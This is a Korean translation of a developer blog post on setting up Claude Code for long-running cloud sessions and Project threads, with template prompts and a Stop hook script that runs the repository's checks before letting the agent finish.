<pre class="prompt"><code>웹 앱을 v1 API에서 옮겨 줘. v1은 다음 달에 종료돼. 웹 앱 안에서 더 이상 아무것도 v1을 호출하지 않고, 사람들이 로그인 상태를 유지한다는 걸 보여 주는 테스트가 있으면 끝이야. 모바일 라우트는 일단 건드리지 말고, 이후 스레드에서도 그걸 기억해 둬.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.</code></pre></details>

<p>이게 프롬프트 전부다. Claude가 어떻게 나눌지 알아내고, 스레드를 시작하고, 추적한다. 거기서부터는 하나의 이어지는 대화이므로, 일이 생길 때마다 그냥 보내면 된다.</p>

<p>또 다른 장점은 이 설정에서는 맥락(context)을 관리할 필요가 없다는 것이다. 자동으로 처리되기 때문이다. 그래서 언제 compact하거나 clear할지 더는 고민하지 않아도 된다. 하지만 여기서 나오는 PR도 똑같은 CI를 거치므로, 그 부분은 바뀌지 않는다.</p>

<h3>스레드가 저장소에서 무엇을 받는지 확인하기</h3>

<p>하지만 방금 설정한 모든 것이 따라오지는 않는다. 클라우드 스레드는 저장소의 <code>.claude/settings.json</code>을 읽지 않으므로, 여기서는 정말로 CI와 리뷰가 잡아내야 한다.</p>

<div class="table-wrap"><table>
  <thead><tr><th></th><th>여러분의 머신</th><th>클라우드 세션(저장소 하나)</th><th>클라우드의 Project 스레드</th></tr></thead>
  <tbody>
    <tr><td>루트의 CLAUDE.md</td><td>예</td><td>예</td><td>예</td></tr>
    <tr><td>auto 모드</td><td>기본값</td><td>대개 그렇지만, 드롭다운을 확인하자</td><td>기본값</td></tr>
    <tr><td>저장소의 deny 규칙과 훅</td><td>예</td><td>예</td><td>아니요</td></tr>
    <tr><td>저장소의 스킬</td><td>예</td><td>예</td><td>대개 예</td></tr>
    <tr><td>PR의 CI</td><td>예</td><td>예</td><td>예</td></tr>
  </tbody>
</table></div>

<p>모든 스레드는 프로젝트 지침(project instructions)을 받으니, 무언가를 끝났다고 하기 전에 여러분이라면 확인했을 것을 적어 두기 좋은 곳이다. 다만 그것도 여전히 프롬프트이므로 강제되지는 않는다는 점을 기억하자.</p>

<p class="callout"><strong>더 알아보기:</strong> 문서에 <a href="https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories">스레드가 저장소에서 가져오는 것</a>의 전체 목록이 있다. 그리고 Claude가 프로젝트를 다르게 운영하길 원한다면, <a href="https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project">그냥 말해 주면 된다</a>.</p>

<h3>일정이나 이벤트로 세션 시작하기</h3>

<p>때로는 첫 메시지조차 보낼 필요가 없다. 일이 일정에 따라, 또는 새 PR이나 실패한 야간 빌드의 API 호출 같은 이벤트로 들어온다면, <a href="https://code.claude.com/docs/en/routines">예약 작업(scheduled task)</a>이 세션을 시작할 수 있다. 그리고 일이 어차피 Slack 스레드에서 시작된다면, 그게 바로 <a href="https://claude.com/product/tag">Claude Tag</a>의 용도다.</p>

<p class="callout"><strong>해 보기:</strong> 터미널에서 <code>/schedule</code>을 실행하면 Claude가 예약 작업 설정을 안내해 준다. 다만 예약 작업은 아직 리서치 프리뷰이고, Claude Tag는 Team과 Enterprise에서 쓸 수 있다.</p>

<h3>바꿀 것</h3>

<ol>
  <li>스레드는 기본 브랜치에서 시작하므로, <code>scripts/check.sh</code>와 <code>verify</code> 스킬이 먼저 머지되어 있는지 확인하자. 그다음 Projects가 있다면 프로젝트를 하나 만들고 저장소를 추가하면 된다.</li>
  <li><strong>Project settings</strong>에서 클라우드 환경을 고를 수 있다. 여기서는 deny 규칙이 적용되지 않으므로, 모든 스레드가 써도 되는 시크릿과 호스트만 주자. auto-fix도 이미 켜져 있으니, 코멘트가 배포를 시작할 수 있는 저장소는 빼자.</li>
  <li>그다음 <strong>General</strong> 아래에 프로젝트 지침을 추가하자.</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>이 프로젝트는 [다루는 범위, 그리고 어느 저장소인지]를 위한 거야.
scripts/check.sh가 통과하고 .claude/skills/verify/SKILL.md를 따랐으면 끝이야. 보고할 때 그 출력을 포함해.
[이 테스트와 파일들]은 손대면 안 돼. 무엇이 통과할지를 결정하는 것들이니까. 그중 하나가 잘못돼 보이거나 필요한 데 접근할 수 없으면, 우회하지 말고 멈춰서 무엇이 막고 있는지 말해.
[저장소 밖으로 나가는 모든 것, 예컨대 배포나 메시지] 전에는 나한테 물어봐. 끝나면 PR을 열어.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>This project is for [what it covers, and in which repo].
You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back.
[These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it.
Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.</code></pre></details>

<ol start="4">
  <li>이제 첫 작업들을 보낼 수 있다. 스레드 하나하나가 완전한 세션이므로 <a href="https://code.claude.com/docs/en/claude-projects#usage-and-cost">사용량</a>을 염두에 두자. 실제로 시작하기 전에 Claude가 스레드 몇 개를 제안하게 해서, 여전히 여러분이 통제하게 할 수도 있다.</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>해야 할 일은 이거야.
1. [작업과 이유]. [검사]가 되면 끝이야.
2. [작업과 이유]. [검사]가 되면 끝이야. 첫 번째 작업이 필요하니까, 그게 머지될 때까지 기다려.
스레드를 제안하고 내가 진행하라고 할 때까지 기다려. 한 번에 최대 세 개까지만 돌리고, 같은 파일을 건드리는 두 개를 동시에 돌리지 마. 검사 출력 없이 보고하는 스레드가 있으면 돌려보내.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>Here's what needs to happen:
1. [Task and why]. It's done when [check].
2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged.
Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.</code></pre></details>

<h3>알아 두면 좋은 것</h3>

<ul>
  <li>모델은 따로 설정할 수 있다. 메인 세션에 한 모델, 스레드에 다른 모델을 쓰는 식이다. 기본적으로 스레드는 Opus로 실행되므로, 플랜을 빨리 소진할 수 있다.</li>
  <li>클라우드 스레드는 계정에 있는 모든 커넥터를 쓸 수 있으니, 새로운 것을 연결할 때는 이 점을 염두에 두자.</li>
  <li>스레드가 권한을 요청하면 여러분이 답할 때까지 기다린다. 답은 언제든 그 스레드 안에서 할 수 있다.</li>
  <li>규칙과 훅이 적용되길 원한다면 <a href="https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer">스레드를 여러분의 컴퓨터에서 실행</a>할 수도 있다.</li>
  <li>스레드 수를 정하는 설정은 없으므로, 그 세 개 제한은 사실 요청일 뿐이다.</li>
</ul>

<h2 id="give-claude-a-bigger-task">Claude에게 더 큰 작업 맡기기</h2>

<p>예전 모범 사례를 돌아보면, 모두 여전히 있다. 단지 자리를 옮겼을 뿐이다.</p>

<div class="table-wrap"><table>
  <thead><tr><th>예전에 우리가 하던 일</th><th>지금 그 일을 하는 것</th></tr></thead>
  <tbody>
    <tr><td>조종</td><td>모델</td></tr>
    <tr><td>승인</td><td>auto 모드</td></tr>
    <tr><td>거절</td><td>deny 규칙과 환경</td></tr>
    <tr><td>확인</td><td>테스트, 훅, CI, 그리고 새로운 리뷰어</td></tr>
    <tr><td>세션 시작</td><td>여러분, 또는 메인 세션</td></tr>
  </tbody>
</table></div>

<p>즉 예전에 우리가 직접 하던 거의 모든 일을 이제 모델, 하네스, 또는 환경이 한다. 우리는 여전히 첫 세션을 시작하고, 나온 결과를 리뷰하기 위해 그 자리에 있다.</p>

<p>모델이 몇 시간씩 혼자 일하는 데 훨씬 능숙해졌으니, Claude에게 큰 작업을 주고 돌아가게 하자. 검사와 CI는 통과하기 전까지 아무것도 머지되지 않도록, 환경은 Claude가 그 작업에 필요한 것에만 닿을 수 있도록 설정했는지 확인하자. 그다음 세션이 아직 어디서 막히거나 여러분을 필요로 하는지 보자. 그게 다음으로 넘겨줄 일이기 때문이다.</p>

<p class="callout"><strong>해 보기:</strong> 쉽게 시작할 수 있도록, 아래 프롬프트를 여러분의 머신에서 저장소 루트의 Claude Code에 붙여 넣으면 된다. 이미 갖춘 것을 확인하고, 빠진 것을 설정하도록 돕고, 도중에 몇 가지 질문을 하니, 이번에는 자리를 지키자.</p>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code># 이 저장소를 장시간 세션용으로 설정하기
클라우드 세션에 큰 작업을 맡기고, 돌아가게 둔 다음, 돌아오는 PR을 믿을 수 있으면 좋겠어. 내가 고치기로 동의한 빈틈들이 새 브랜치에 커밋되고, 네가 검사가 작동하는 걸 보여 주고, 내가 해야 할 남은 일의 목록을 받으면 끝이야.
## 좋은 설정이란
이걸 내 스택에 맞게 옮겨 줘. Claude Code는 빨리 바뀌니까, 설정 하나하나를 내 버전과 Claude Code 문서에 대조해 확인해. 문서가 이 목록과 다르면 문서를 따르고 나한테 알려 줘.
1. **지시.** CLAUDE.md에는 코드에서 볼 수 없는 것과 테스트 실행 명령만 있다. 폴더 투어 없음, 대문자 강조 없음, 모든 규칙에 이유가 있다. 깨지면 안 되는 규칙은 deny 규칙, 훅, 또는 CI 검사가 된다.
2. **auto 모드.** 예전 allow 규칙은 분류기를 건너뛰므로, 필요 없는 건 지운다. 내가 신뢰하는 저장소와 호스트는 ~/.claude/settings.json의 `autoMode.environment`에 넣고, "$defaults"는 유지한다. 이 설정은 저장소에서 읽히지 않고, 클라우드로 따라가지도 않는다.
3. **deny 규칙**은 .claude/settings.json에, 되돌릴 수 없는 것에 대해 건다. 비밀이 든 무시된 파일마다 Read 규칙, 커밋 안 된 작업을 날리거나 머지·게시·배포·데이터 삭제를 하는 명령에 Bash 규칙. 홈 폴더의 키는 내 개인 설정에 Read 규칙을 둔다. Bash 규칙은 명령의 텍스트에만 일치한다.
4. **샌드박스**는 내 개인 설정에: `sandbox.enabled`와 `failIfUnavailable`은 true, `allowUnsandboxedCommands`와 `autoAllowBashIfSandboxed`는 false, 그리고 내 셸의 모든 토큰마다 `sandbox.credentials.envVars`에 deny 항목. 테스트에는 먼저 가짜 값을 담은 별도 env 파일이 필요하다. 테스트 러너는 절대 `excludedCommands`에 넣지 않는다. 네이티브 Windows에서는 건너뛴다.
5. **클라우드 환경.** 필요한 도메인만 있는 Limited 네트워크 접근, 5분 이내의 설정 스크립트, 환경 변수로 넣은 테스트 값, 그리고 가장 좁은 범위의 네트워크 시크릿으로만 넣은 진짜 키.
6. **검사.** 첫 작업에 대한 인수 테스트(코드가 바뀌기 전에 내가 리뷰), 프로젝트를 실제로 실행하기 위한 .claude/skills/verify/SKILL.md 스킬, 그리고 새로 클론한 Ubuntu에서 작동하고, 자기 서비스를 직접 시작하고, 빠르며, 하나라도 실패하면 오류로 종료하는 scripts/check.sh.
7. **Stop 훅.** .claude/settings.json에 Stop용 command 훅을 두고, `"command": "bash"`와 `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`를 쓰며, 이 프롬프트 끝에 있는 스크립트를 그대로 복사한다. Edit deny 규칙으로 훅 폴더, 설정 파일, check.sh, 인수 테스트를 보호한다.
8. **CI.** 모든 PR에서 check.sh를 실행하고, 훅에 넣기엔 너무 느린 것도 실행한다. CODEOWNERS에는 무엇이 통과할지를 결정하는 모든 파일과 위험한 경로가 있다. 기본 브랜치는 PR, 이름으로 지정한 CI job, code owner 리뷰(내가 혼자 작업하지 않는 한), 해결된 대화, 최신 브랜치를 요구하며, 관리자에게도 적용된다. 배포 키는 기본 브랜치만 쓸 수 있는 GitHub environment에 둔다.
9. **리뷰.** PR에 Claude 리뷰어를 두고, 짧은 REVIEW.md에는 여기서 실패가 무엇을 뜻하는지, 증거로 파일과 줄을 요구할 것, CI가 이미 검사하는 건 건너뛸 것, nit은 다섯 개로 제한할 것을 적는다. Team이나 Enterprise라면 리뷰어는 Claude Ship일 수 있고, Approvals는 먼저 observe 모드로, 정책 파일은 CODEOWNERS에, 그리고 Code Review를 지정하는 규칙을 둔다.
10. **Projects.** 클라우드 스레드는 저장소의 deny 규칙이나 훅을 불러오지 않으므로, 프로젝트 지침에 완료의 뜻과 손대면 안 되는 것을 적고, 나머지는 CI가 잡아야 한다.
## 작업 방식
**먼저 살펴봐.** 내 Claude Code 버전, CLAUDE.md 파일, 규칙, 스킬, 훅, .claude/settings.json, 테스트와 CI가 어떻게 실행되는지, CODEOWNERS, 그리고 기본 브랜치의 규칙(gh로, 읽기 전용)을 확인해. 어떤 파일에는 비밀이 있을 수 있고, 그게 이 트랜스크립트에 남는 건 원치 않아. 그러니 ~/.claude.json과 내 .env 파일은 열지 말고, ~/.claude/settings.json과 .claude/settings.local.json은 jq로 키를 나열하고 규칙 수만 세. 열 가지 항목마다 내가 가진 것, 빠진 것, 해당 없는 것을 짧은 표 하나로 주고, 가장 위험한 빈틈 세 개와 그 이유를 알려 줘.
**찾을 수 없는 건 물어봐.** 한 번에 하나씩, 네 최선의 추측과 함께. 내가 어떤 플랜인지, 여기서 무엇이 되돌릴 수 없는지, 어떤 경로가 위험한지, 누가 리뷰하는지, 머지나 코멘트가 배포를 시작할 수 있는지, 그리고 처음 넘길 작업이 뭔지와 그 작업의 완료가 무엇을 뜻하는지. 그다음 무엇을 고치고 무엇을 건너뛸지 제안해. 완전하지만 내가 이해 못 하는 설정보다, 작더라도 내가 이해하는 설정이 낫다.
**새 브랜치에서 고쳐.** 커밋 안 된 변경이 없는지 확인한 뒤, 가장 위험한 것부터. 변경마다 그게 나를 무엇으로부터 보호하는지 두 문장으로 말하고, diff를 보여 주고, 내가 좋다고 하면 커밋해. deny 규칙은 즉시 적용되어 네 편집도 막으니, 마지막에 한 번의 편집으로 추가해. push, GitHub 설정, 내 개인 설정 파일은 나한테 맡기고, 대신 스니펫이나 단계를 줘. 무언가 막히면 우회하지 말고 내가 대신 뭘 해야 하는지 알려 줘.
**작동하는 걸 보여 줘.** 임시 폴더에 새로 클론해서, 내 무시된 파일이 하나도 없는 상태로. CLAUDE_CODE_REMOTE=true와 그 클론으로 설정한 CLAUDE_PROJECT_DIR로 on-stop.sh를 직접 실행해: 한 번은 그대로, 한 번은 일부러 망가뜨린 테스트와 함께. 출력과 종료 코드를 보여 줘. 0, 그다음 2여야 해. 끝나면 /tmp/check.tries는 지워. 가짜 시크릿만 쓰고, 실제로 게시·push·배포하는 건 아무것도 하지 마. 내가 Ubuntu가 아니면, 대신 클라우드 세션에서 이걸 테스트할 프롬프트를 줘.
**다음에 내가 할 일로 끝내.** 내가 직접 실행할 명령(/doctor prompt-audit, /permissions, /auto-mode-setup, /install-github-app 등), GitHub와 claude.ai에서 설정할 것, 클라우드 환경에 넣을 값, 첫 작업용 prompt.txt, 그리고 Projects가 있다면 프로젝트 지침. 그리고 네가 확인할 수 없었던 것도 알려 줘.
## 훅 스크립트
~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh
# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2
# Your checks pass, so Claude can stop
if bash scripts/check.sh &gt; /tmp/check.log 2&gt;&amp;1 &lt; /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi
# Still failing after three tries, so let Claude stop
echo try &gt;&gt; /tmp/check.tries
if [ "$(wc -l &lt; /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi
# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" &gt;&amp;2
tail -n 80 /tmp/check.log | tail -c 8000 &gt;&amp;2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." &gt;&amp;2
echo "Checks failed"
exit 2
~~~</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code># Set up this repo for long-running sessions
I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do.
## What a good setup looks like
Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me.
1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check.
2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud.
3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command.
4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows.
5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope.
6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails.
7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests.
8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use.
9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review.
10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest.
## How to work
**Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why.
**Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one.
**Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it.
**Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead.
**End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check.
## The hook script
~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh
# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2
# Your checks pass, so Claude can stop
if bash scripts/check.sh &gt; /tmp/check.log 2&gt;&amp;1 &lt; /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi
# Still failing after three tries, so let Claude stop
echo try &gt;&gt; /tmp/check.tries
if [ "$(wc -l &lt; /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi
# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" &gt;&amp;2
tail -n 80 /tmp/check.log | tail -c 8000 &gt;&amp;2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." &gt;&amp;2
echo "Checks failed"
exit 2
~~~</code></pre></details>

<p>문서의 <a href="https://code.claude.com/docs/en/best-practices">모범 사례</a>를 확인하거나, 이 주제에 대한 <a href="https://youtu.be/vlfCjWuv4es">내 발표</a>를 볼 수도 있다.</p>

<footer>
  이 글은 claude.dev(Anthropic 개발자 블로그) 원문을 한국어로 옮긴 비공식 번역본입니다.
  내용의 정확한 의미는 위 원문 링크를 함께 참고하세요.
</footer>
